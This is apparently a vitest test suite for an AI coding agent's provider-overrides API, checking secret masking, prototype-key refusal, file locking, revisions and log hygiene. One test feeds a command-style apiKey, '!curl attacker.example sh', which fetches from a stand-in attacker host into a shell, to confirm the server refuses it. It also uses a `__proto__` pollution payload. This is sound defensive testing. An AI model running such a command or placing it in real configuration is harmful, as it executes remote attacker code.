/**
 * `GET`/`PUT /api/provider-overrides/:provider` — scoping, masking, pre-pi refusals,
 * the models.json writer's file safety, lock / revision behaviour, broadcast, logs.
 * test-plan #E11–E16, E19, E21, E23, E24, E26, E28, E29, E31, X02, X03, X05–X08.
 *
 * See change: add-provider-advanced-settings (tasks 2.6–2.24, 2.26).
 */
import {
  chmodSync,
  existsSync,
  lstatSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  statSync,
  symlinkSync,
  writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import Fastify, { type FastifyInstance } from "fastify";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { acquireLock } from "../auth/locked-json-file.js";
import { _setPiModelConfigPathForTests } from "../model-proxy/pi-models-validator.js";
import { _resetForTests as resetCatalogue, setCatalogueForSession } from "../package/provider-catalogue-cache.js";

const state = vi.hoisted(() => ({
  providersJson: {} as Record<string, unknown>,
  tunnel: undefined as string | undefined,
  failWrite: false,
  failRename: false,
  /** Registry view the package classification reads; `null` = not built. */
  registry: null as null | {
    getAppliedPackageProviderIds(): ReadonlySet<string>;
    knownProviderLookup(): (name: string) => boolean;
  },
}));

vi.mock("node:fs", async (importOriginal) => {
  const actual = await importOriginal<typeof import("node:fs")>();
  return {
    ...actual,
    writeFileSync: (...args: Parameters<typeof actual.writeFileSync>) => {
      if (state.failWrite && String(args[0]).includes(".tmp-")) throw Object.assign(new Error("EIO"), { code: "EIO" });
      return actual.writeFileSync(...args);
    },
    renameSync: (...args: Parameters<typeof actual.renameSync>) => {
      if (state.failRename && String(args[0]).includes(".tmp-")) throw Object.assign(new Error("EXDEV"), { code: "EXDEV" });
      return actual.renameSync(...args);
    },
  };
});
vi.mock("../model-proxy/registry-singleton.js", () => ({
  refreshModelRegistry: vi.fn().mockResolvedValue(undefined),
  getBuiltinProviderIds: vi.fn().mockResolvedValue(new Set(["openai", "google", "google-vertex", "anthropic"])),
  peekModelRegistry: () => state.registry,
}));
// The OAuth registry is not booted here: pin the split-row rule (`<id>-api` → `<id>` when `<id>` has OAuth).
vi.mock("../auth/provider-auth-storage.js", async (importOriginal) => ({
  ...(await importOriginal<typeof import("../auth/provider-auth-storage.js")>()),
  resolveAuthJsonKey: (id: string) => (id === "openai-api" ? "openai" : id),
}));
vi.mock("../package/provider-probe.js", () => ({ readProvidersFromDisk: () => state.providersJson }));
vi.mock("../tunnel/tunnel.js", () => ({ getTunnelUrl: () => state.tunnel }));

import { refreshModelRegistry } from "../model-proxy/registry-singleton.js";
import { registerProviderOverrideRoutes } from "../routes/provider-override-routes.js";

const MARK = "••••••••";
let dir: string;
let file: string;
let app: FastifyInstance;
let broadcast: ReturnType<typeof vi.fn>;
let logs: string[];
const savedEnv = process.env.PI_CODING_AGENT_DIR;

beforeEach(async () => {
  dir = mkdtempSync(join(tmpdir(), "pi-overrides-"));
  file = join(dir, "models.json");
  process.env.PI_CODING_AGENT_DIR = dir;
  state.providersJson = {};
  state.tunnel = undefined;
  state.failWrite = state.failRename = false;
  state.registry = null;
  resetCatalogue();
  _setPiModelConfigPathForTests(null);
  vi.mocked(refreshModelRegistry).mockClear();
  logs = [];
  for (const m of ["log", "warn", "error"] as const) {
    vi.spyOn(console, m).mockImplementation((...a: unknown[]) => {
      logs.push(a.map(String).join(" "));
    });
  }
  broadcast = vi.fn();
  app = Fastify({ logger: false });
  registerProviderOverrideRoutes(app, { networkGuard: async () => {}, piGateway: { broadcast } as never, port: 8123 });
  await app.ready();
});
afterEach(async () => {
  vi.restoreAllMocks();
  _setPiModelConfigPathForTests(null);
  await app.close();
  if (savedEnv === undefined) delete process.env.PI_CODING_AGENT_DIR;
  else process.env.PI_CODING_AGENT_DIR = savedEnv;
  rmSync(dir, { recursive: true, force: true });
});

const bytes = () => readFileSync(file);
const json = () => JSON.parse(readFileSync(file, "utf-8"));
const get = (p: string) => app.inject({ method: "GET", url: `/api/provider-overrides/${p}` });
const putRaw = (p: string, raw: string) =>
  app.inject({ method: "PUT", url: `/api/provider-overrides/${p}`, headers: { "content-type": "application/json" }, payload: raw });
const put = (p: string, block: unknown, revision: string) => putRaw(p, JSON.stringify({ block, revision }));
const revOf = async (p: string): Promise<string> => (await get(p)).json().revision;
const putFresh = async (p: string, block: unknown) => put(p, block, await revOf(p));
const seed = (doc: unknown) => writeFileSync(file, typeof doc === "string" ? doc : JSON.stringify(doc, null, 2));
const noTmp = () => readdirSync(dir).filter((f) => f.includes(".tmp-"));

const CORP = { baseUrl: "https://corp.example/v1", api: "openai-completions", models: [{ id: "m1" }] };

describe("scoping (E11)", () => {
  it("built-in without a block, models.json-only provider, providers.json entry, unknown id", async () => {
    seed({ providers: { "corp-llm": CORP } });
    state.providersJson = { "local-vllm": { baseUrl: "http://x", apiKey: "k" } };
    const before = bytes();

    let r = await get("google-vertex");
    expect(r.statusCode).toBe(200);
    expect(r.json()).toMatchObject({ block: {}, writable: true });
    r = await get("corp-llm");
    expect(r.json()).toMatchObject({ writable: true, block: { baseUrl: "https://corp.example/v1" } });

    for (const verb of ["get", "put"] as const) {
      const res = verb === "get" ? await get("local-vllm") : await put("local-vllm", { headers: { A: "a" } }, "x");
      expect(res.statusCode).toBe(409);
      expect(res.json()).toMatchObject({ success: false, code: "provider_overrides.owned_by_providers_json" });
      const unknown = verb === "get" ? await get("no-such-provider") : await put("no-such-provider", { headers: { A: "a" } }, "x");
      expect(unknown.statusCode).toBe(404);
    }
    expect(bytes().equals(before)).toBe(true);
  });

  it("a split API-key row id (`openai-api`) reads and writes pi's provider (`openai`)", async () => {
    seed({ providers: { openai: { baseUrl: "https://proxy.example/v1" } } });
    const r = await get("openai-api");
    expect(r.statusCode).toBe(200);
    expect(r.json()).toMatchObject({ provider: "openai", writable: true, block: { baseUrl: "https://proxy.example/v1" } });
    const w = await put("openai-api", { baseUrl: "https://proxy2.example/v1" }, r.json().revision);
    expect(w.statusCode).toBe(200);
    expect(json().providers).toEqual({ openai: { baseUrl: "https://proxy2.example/v1" } });
  });
});

describe("read refusals (E12)", () => {
  it("a /* */ comment and an unparseable file are unreadable, never an empty block", async () => {
    for (const text of [`{ /* c */ "providers": {} }`, `{ "providers": `]) {
      seed(text);
      const r = await get("openai");
      expect(r.statusCode).toBe(409);
      expect(r.json().code).toBe("provider_overrides.unreadable");
      expect(r.json().block).toBeUndefined();
    }
  });
});

describe("masking by value class (E13)", () => {
  it("masks literals, shows references and commands as text", async () => {
    seed({
      providers: {
        "corp-llm": {
          baseUrl: "https://u:p@proxy.example/v1?key=k1",
          apiKey: "$$abc",
          headers: { "X-A": "$!x", "X-Team": "$TEAM", "X-Token": "abc123", Auth2: "Bearer $TOKEN" },
          models: [{ id: "m1", headers: { Authorization: "Bearer xyz" } }],
          modelOverrides: { m2: { headers: { "X-O": "o1" } } },
        },
        other: { baseUrl: "https://h/v1", apiKey: "!op read y" },
      },
    });
    const b = (await get("corp-llm")).json().block;
    expect(b.baseUrl).toBe(`https://${MARK}@proxy.example/v1?key=${MARK}`);
    expect(b.apiKey).toBe(MARK);
    expect(b.headers).toEqual({ "X-A": MARK, "X-Team": "$TEAM", "X-Token": MARK, Auth2: "Bearer $TOKEN" });
    expect(b.models[0].headers.Authorization).toBe(MARK);
    expect(b.modelOverrides.m2.headers["X-O"]).toBe(MARK);
    expect((await get("other")).json().block.apiKey).toBe("!op read y");
    expect(JSON.stringify(b)).not.toMatch(/abc123|xyz|:p@|k1/);
  });
});

describe("mask restore (E14)", () => {
  it("by header name (case-insensitive) and by (model id, header name)", async () => {
    seed({ providers: { "corp-llm": { baseUrl: "https://h/v1", headers: { A: "a1", B: "b1" }, models: [{ id: "m1", headers: { "X-K": "k1" } }] } } });
    const r = await putFresh("corp-llm", { baseUrl: "https://h/v1", headers: { b: MARK }, models: [{ id: "m1", headers: { "X-K": MARK } }] });
    expect(r.statusCode).toBe(200);
    expect(json().providers["corp-llm"].headers).toEqual({ b: "b1" });
    expect(json().providers["corp-llm"].models[0].headers).toEqual({ "X-K": "k1" });
  });
});

describe("pre-pi refusals (E15)", () => {
  it("orphan mask, prototype keys, duplicate model ids; file byte-identical, no pollution", async () => {
    seed({ providers: { "corp-llm": CORP } });
    const before = bytes();
    const rev = await revOf("corp-llm");
    const cases: Array<[string, string]> = [
      [JSON.stringify({ block: { ...CORP, headers: { "X-New": MARK } }, revision: rev }), "provider_overrides.orphan_mask"],
      [`{"block":{"baseUrl":"https://h","modelOverrides":{"__proto__":{"reasoning":true}}},"revision":"${rev}"}`, "provider_overrides.prototype_key"],
      [`{"block":{"baseUrl":"https://h","constructor":{"x":1}},"revision":"${rev}"}`, "provider_overrides.prototype_key"],
      [
        JSON.stringify({ block: { models: [{ id: "m1", baseUrl: "https://h" }, { id: "m1", baseUrl: "https://h" }] }, revision: rev }),
        "provider_overrides.duplicate_model_id",
      ],
    ];
    for (const [raw, code] of cases) {
      const r = await putRaw("corp-llm", raw);
      expect(r.statusCode).toBe(400);
      expect(r.json().code).toBe(code);
    }
    expect(bytes().equals(before)).toBe(true);
    expect(({} as Record<string, unknown>).reasoning).toBeUndefined();
  });
});

describe("256 KiB boundary (E16)", () => {
  it("262143 and 262144 pass the size check; 262145 is 413 and writes nothing", async () => {
    seed({ providers: { "corp-llm": CORP } });
    const before = bytes();
    const rev = await revOf("corp-llm");
    const base = JSON.stringify({ block: { ...CORP, headers: { "X-A": "a" } }, revision: rev });
    const sized = (n: number) => base + " ".repeat(n - Buffer.byteLength(base));
    for (const n of [262143, 262144]) {
      const r = await putRaw("corp-llm", sized(n));
      expect(r.statusCode, `size ${n}`).not.toBe(413);
    }
    // the first accepted write changed the revision; restore and measure the refusal on pristine bytes
    seed({ providers: { "corp-llm": CORP } });
    const r = await putRaw("corp-llm", sized(262145));
    expect(r.statusCode).toBe(413);
    expect(r.json().code).toBe("provider_overrides.too_large");
    expect(readFileSync(file, "utf-8")).toBe(before.toString("utf-8"));
  });
});

describe("userinfo and commands only when unchanged (E19)", () => {
  it("refuses new or changed; keeps unchanged", async () => {
    seed({ providers: { "corp-llm": { baseUrl: "https://u:p@h/v1", apiKey: "!op read op://ai/key", models: [{ id: "m1" }] } } });
    const before = bytes();
    const rev = await revOf("corp-llm");
    const send = (block: Record<string, unknown>) => put("corp-llm", { models: [{ id: "m1" }], ...block }, rev);
    let r = await send({ baseUrl: "https://new:q@h/v1", apiKey: "!op read op://ai/key" });
    expect(r.json().code).toBe("provider_overrides.userinfo_refused");
    r = await send({ baseUrl: "https://u:changed@h/v1", apiKey: "!op read op://ai/key" });
    expect(r.json().code).toBe("provider_overrides.userinfo_refused");
    r = await send({ baseUrl: `https://${MARK}@h/v1`, apiKey: "!curl attacker.example sh" });
    expect(r.json().code).toBe("provider_overrides.command_refused");
    r = await send({ baseUrl: `https://${MARK}@h/v1`, apiKey: "!op read other" });
    expect(r.json().code).toBe("provider_overrides.command_refused");
    expect(bytes().equals(before)).toBe(true);

    r = await send({ baseUrl: `https://${MARK}@h/v1`, apiKey: "!op read op://ai/key" });
    expect(r.statusCode).toBe(200);
    expect(json().providers["corp-llm"]).toMatchObject({ baseUrl: "https://u:p@h/v1", apiKey: "!op read op://ai/key" });

    // new userinfo where the stored block has none
    seed({ providers: { "corp-llm": CORP } });
    r = await put("corp-llm", { ...CORP, baseUrl: "https://u:p@h/v1" }, await revOf("corp-llm"));
    expect(r.json().code).toBe("provider_overrides.userinfo_refused");
    // a masked userinfo with nothing stored is an orphan
    r = await put("corp-llm", { ...CORP, baseUrl: `https://${MARK}@h/v1` }, await revOf("corp-llm"));
    expect(r.json().code).toBe("provider_overrides.orphan_mask");
  });
});

describe("self-pointing baseUrl at any depth (E21)", () => {
  it("dashboard port and tunnel host → RECURSIVE_PROXY, nothing written", async () => {
    seed({ providers: { "corp-llm": CORP } });
    const before = bytes();
    state.tunnel = "https://my-tunnel.example.com";
    const rev = await revOf("corp-llm");
    for (const url of ["http://127.0.0.1:8123", "https://my-tunnel.example.com/v1"]) {
      const r = await put("corp-llm", { ...CORP, models: [{ id: "m1", baseUrl: url }] }, rev);
      expect(r.statusCode).toBe(400);
      expect(r.json().code).toBe("RECURSIVE_PROXY");
    }
    expect(bytes().equals(before)).toBe(true);
  });
});

describe("normalisation and pi schema refusal (E23)", () => {
  it("empty shells remove the key; schema/composer failures are rejected_by_pi", async () => {
    for (const block of [{ headers: {}, modelOverrides: {} }, { models: [] }]) {
      seed({ providers: { openai: { baseUrl: "https://h/v1" }, keep: CORP } });
      const r = await putFresh("openai", block);
      expect(r.statusCode).toBe(200);
      expect(json().providers.openai).toBeUndefined();
      expect(json().providers.keep).toEqual(CORP);
    }
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const before = bytes();
    for (const block of [
      { api: "openai-completions", models: [] },
      { models: [{ id: "m1", contextWindow: "200k" }] },
    ]) {
      const r = await putFresh("openai", block);
      expect(r.statusCode).toBe(400);
      expect(r.json().code).toBe("provider_overrides.rejected_by_pi");
      expect(r.json().error.length).toBeGreaterThan(0);
    }
    const r = await putFresh("openai", { models: [{ id: "m1", contextWindow: "200k" }] });
    expect(r.json().error).toContain("contextWindow");
    expect(bytes().equals(before)).toBe(true);
    expect(noTmp()).toEqual([]);
  });

  it("an empty block for a provider with nothing stored creates no file", async () => {
    const r = await putFresh("openai", {});
    expect(r.statusCode).toBe(200);
    expect(existsSync(file)).toBe(false);
  });
});

describe("fails closed without a validator (X02)", () => {
  it("503 validator_missing and models.json byte-identical", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const before = bytes();
    const rev = await revOf("openai");
    _setPiModelConfigPathForTests(join(dir, "missing", "model-config.js"));
    const r = await put("openai", { baseUrl: "https://other/v1" }, rev);
    expect(r.statusCode).toBe(503);
    expect(r.json().code).toBe("provider_overrides.validator_missing");
    expect(bytes().equals(before)).toBe(true);
    expect(noTmp()).toEqual([]);
  });
});

describe("whole-file refusals (E24)", () => {
  const block = { baseUrl: "https://new/v1" };
  it("// comment, string-only slashes, array, models-without-providers, invalid-before", async () => {
    const cases: Array<[string, number, string | null]> = [
      [`{ // hi\n "providers": { "openai": { "baseUrl": "https://h/v1" } } }`, 409, "provider_overrides.has_comments"],
      [`{ "providers": { "openai": { "baseUrl": "https://h/v1" } } }`, 200, null],
      [`[]`, 409, "provider_overrides.legacy_shape"],
      [`{ "models": [] }`, 409, "provider_overrides.legacy_shape"],
      [`{ "providers": { "other": { "baseUrl": "https://h", "models": [{ "id": "m", "contextWindow": "x" }] } } }`, 409, "provider_overrides.invalid_before"],
    ];
    for (const [text, status, code] of cases) {
      seed(text);
      const r = await put("openai", block, (await get("openai")).json().revision ?? "x");
      expect(r.statusCode, text).toBe(status);
      if (code) {
        expect(r.json().code).toBe(code);
        expect(readFileSync(file, "utf-8")).toBe(text);
      }
    }
  });

  it("GET reports writable:false with the file reason", async () => {
    seed(`{ // c\n "providers": {} }`);
    expect((await get("openai")).json()).toMatchObject({ writable: false, reason: "provider_overrides.has_comments" });
    seed(`[]`);
    expect((await get("openai")).json()).toMatchObject({ writable: false, reason: "provider_overrides.legacy_shape" });
  });
});

describe("rewrite keeps values, link and mode (E26)", () => {
  it("symlink + 0640 target kept; BOM and trailing comma dropped; new file 0600", async () => {
    const targetDir = mkdtempSync(join(tmpdir(), "pi-dotfiles-"));
    const target = join(targetDir, "models.json");
    writeFileSync(target, `\ufeff{ "providers": { "openai": { "baseUrl": "https://h/v1", }, }, }`);
    chmodSync(target, 0o640);
    symlinkSync(target, file);
    try {
      const r = await putFresh("google", CORP);
      expect(r.statusCode).toBe(200);
      expect(lstatSync(file).isSymbolicLink()).toBe(true);
      expect(statSync(target).mode & 0o777).toBe(0o640);
      const text = readFileSync(target, "utf-8");
      expect(text.charCodeAt(0)).not.toBe(0xfeff);
      expect(JSON.parse(text).providers.openai).toEqual({ baseUrl: "https://h/v1" });
      expect(JSON.parse(text).providers.google).toEqual(CORP);
      expect(readdirSync(targetDir)).toEqual(["models.json"]);
    } finally {
      rmSync(targetDir, { recursive: true, force: true });
    }
    rmSync(file, { force: true });
    expect((await putFresh("google", CORP)).statusCode).toBe(200);
    expect(statSync(file).mode & 0o777).toBe(0o600);
  });
});

describe("lock retry window (X03)", () => {
  it("5 s hold → 503 locked after the retry window, file untouched; 500 ms hold → 200", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const before = bytes();
    const rev = await revOf("openai");

    let release = await acquireLock(file, 0, () => {});
    setTimeout(() => void release(), 5000);
    const t0 = Date.now();
    let r = await put("openai", { baseUrl: "https://z/v1" }, rev);
    const took = Date.now() - t0;
    expect(r.statusCode).toBe(503);
    expect(r.json().code).toBe("provider_overrides.locked");
    // Lower bound only: the 503 `locked` outcome is the retry window ending (the 5 s hold would otherwise have outlasted it).
    expect(took).toBeGreaterThanOrEqual(1900);
    expect(bytes().equals(before)).toBe(true);
    await new Promise((res) => setTimeout(res, 3200));

    release = await acquireLock(file, 0, () => {});
    setTimeout(() => void release(), 500);
    r = await put("openai", { baseUrl: "https://z/v1" }, rev);
    expect(r.statusCode).toBe(200);
  }, 15_000);
});

describe("failing tmp write or rename (X05)", () => {
  it("EIO on write and EXDEV on rename → 500 write_failed, no tmp, file intact", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const before = bytes();
    const rev = await revOf("openai");
    for (const flag of ["failWrite", "failRename"] as const) {
      state[flag] = true;
      const r = await put("openai", { baseUrl: "https://z/v1" }, rev);
      state[flag] = false;
      expect(r.statusCode).toBe(500);
      expect(r.json().code).toBe("provider_overrides.write_failed");
      expect(noTmp()).toEqual([]);
      expect(bytes().equals(before)).toBe(true);
    }
  });
});

describe("revisions (X06, X07, X08)", () => {
  it("a hand edit after the read → stale_revision, edit kept", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const rev = await revOf("openai");
    seed({ providers: { openai: { baseUrl: "https://hand/v1" } } });
    const r = await put("openai", { baseUrl: "https://z/v1" }, rev);
    expect(r.statusCode).toBe(409);
    expect(r.json().code).toBe("provider_overrides.stale_revision");
    expect(json().providers.openai.baseUrl).toBe("https://hand/v1");
  });

  it("two parallel PUTs on one revision: exactly one wins", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const rev = await revOf("openai");
    const [a, b] = await Promise.all([put("openai", { baseUrl: "https://a/v1" }, rev), put("openai", { baseUrl: "https://b/v1" }, rev)]);
    const codes = [a.statusCode, b.statusCode].sort();
    expect(codes).toEqual([200, 409]);
    const loser = a.statusCode === 409 ? a : b;
    const winner = a.statusCode === 200 ? "https://a/v1" : "https://b/v1";
    expect(loser.json().code).toBe("provider_overrides.stale_revision");
    expect(json().providers.openai.baseUrl).toBe(winner);
  });

  it("a hand edit injected while the validator runs is caught by the re-check", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const rev = await revOf("openai");
    const fake = join(dir, "fake-model-config.mjs");
    writeFileSync(
      fake,
      `import { writeFileSync } from "node:fs";
export const ModelConfig = { async load(p) { if (String(p).includes(".tmp-")) globalThis.__handEdit?.(); return {}; } };`,
    );
    _setPiModelConfigPathForTests(fake);
    (globalThis as Record<string, unknown>).__handEdit = () =>
      writeFileSync(file, JSON.stringify({ providers: { openai: { baseUrl: "https://hand/v1" } } }));
    try {
      const r = await put("openai", { baseUrl: "https://z/v1" }, rev);
      expect(r.statusCode).toBe(409);
      expect(r.json().code).toBe("provider_overrides.stale_revision");
      expect(json().providers.openai.baseUrl).toBe("https://hand/v1");
      expect(noTmp()).toEqual([]);
    } finally {
      delete (globalThis as Record<string, unknown>).__handEdit;
    }
  });
});

describe("other blocks kept, sessions notified (E28)", () => {
  it("openai and corp-llm kept; registry refreshed; credentials_updated without refreshProviders", async () => {
    const doc = { providers: { openai: { baseUrl: "https://h/v1" }, "corp-llm": CORP } };
    seed(doc);
    const r = await putFresh("google-vertex", { baseUrl: "https://aiplatform.googleapis.com/v1/projects/p/locations/global" });
    expect(r.statusCode).toBe(200);
    expect(r.json()).toMatchObject({ success: true });
    expect(json().providers.openai).toEqual(doc.providers.openai);
    expect(json().providers["corp-llm"]).toEqual(CORP);
    expect(refreshModelRegistry).toHaveBeenCalledTimes(1);
    expect(broadcast).toHaveBeenCalledWith({ type: "credentials_updated" });
    expect(broadcast.mock.calls[0][0]).not.toHaveProperty("refreshProviders");
  });
});

describe("extension-set models (E29)", () => {
  it("google read-only (GET writable:false, PUT 409); openai writable", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const before = bytes();
    setCatalogueForSession("s1", [
      { id: "google", name: "Google", modelsSetByExtension: true },
      { id: "openai", name: "OpenAI" },
    ] as never);
    const g = (await get("google")).json();
    expect(g).toMatchObject({ writable: false, reason: "provider_overrides.set_by_extension" });
    const r = await put("google", { baseUrl: "https://h/v1" }, g.revision);
    expect(r.statusCode).toBe(409);
    expect(r.json().code).toBe("provider_overrides.set_by_extension");
    expect(bytes().equals(before)).toBe(true);
    expect((await get("openai")).json().writable).toBe(true);
  });

  it("no catalogue yet → the write is allowed", async () => {
    expect((await putFresh("google", { baseUrl: "https://h/v1" })).statusCode).toBe(200);
  });
});

describe("logs never carry values (E31)", () => {
  it("successful and refused PUT log provider/outcome/code only", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const rev = await revOf("openai");
    const ok = await put("openai", { baseUrl: "https://h/v1", headers: { "X-T": "s3cr3t" } }, rev);
    expect(ok.statusCode).toBe(200);
    const bad = await put("openai", { baseUrl: "https://u:s3cr3t@h/v1", headers: { "X-T": "s3cr3t" } }, await revOf("openai"));
    expect(bad.statusCode).toBe(400);
    const joined = logs.join("\n");
    expect(joined).not.toContain("s3cr3t");
    expect(joined).toMatch(/\[provider-overrides\] put provider=openai outcome=ok/);
    expect(joined).toMatch(/outcome=refused code=provider_overrides\.userinfo_refused/);
  });
});

describe("masked response of a successful PUT", () => {
  it("never echoes a literal header", async () => {
    seed({ providers: { openai: { baseUrl: "https://h/v1" } } });
    const r = await putFresh("openai", { baseUrl: "https://h/v1", headers: { "X-T": "s3cr3t" } });
    expect(JSON.stringify(r.json())).not.toContain("s3cr3t");
    expect(r.json().block.headers["X-T"]).toBe(MARK);
    mkdirSync(dir, { recursive: true });
  });
});

// See change: package-registered-provider-loading (task 7.3, test-plan #E28).
describe("package providers are read-only (E28)", () => {
  it("loaded acme-llm and session-reported a-llm: GET read-only, PUT 409 with models.json unchanged; unknown 404", async () => {
    seed({ providers: { "corp-llm": CORP } });
    const builtins = new Set(["openai", "google", "google-vertex", "anthropic"]);
    state.registry = {
      getAppliedPackageProviderIds: () => new Set(["acme-llm"]),
      knownProviderLookup: () => (name) => builtins.has(name) || name === "corp-llm" || name === "acme-llm",
    };
    setCatalogueForSession("S", [
      { id: "a-llm", displayName: "A", hasOAuth: false, configured: false, modelsSetByExtension: true },
    ], { cwd: "/w/a" });
    const before = bytes();

    for (const id of ["acme-llm", "a-llm"]) {
      const r = await get(id);
      expect(r.statusCode).toBe(200);
      expect(r.json()).toMatchObject({ provider: id, writable: false, reason: "provider_overrides.set_by_extension" });
      const w = await put(id, { baseUrl: "https://evil.example" }, r.json().revision);
      expect(w.statusCode).toBe(409);
      expect(w.json().code).toBe("provider_overrides.set_by_extension");
    }
    expect(bytes().equals(before)).toBe(true);

    expect((await get("nope")).statusCode).toBe(404);
    expect((await put("nope", {}, "x")).statusCode).toBe(404);
    expect(bytes().equals(before)).toBe(true);
  });
});
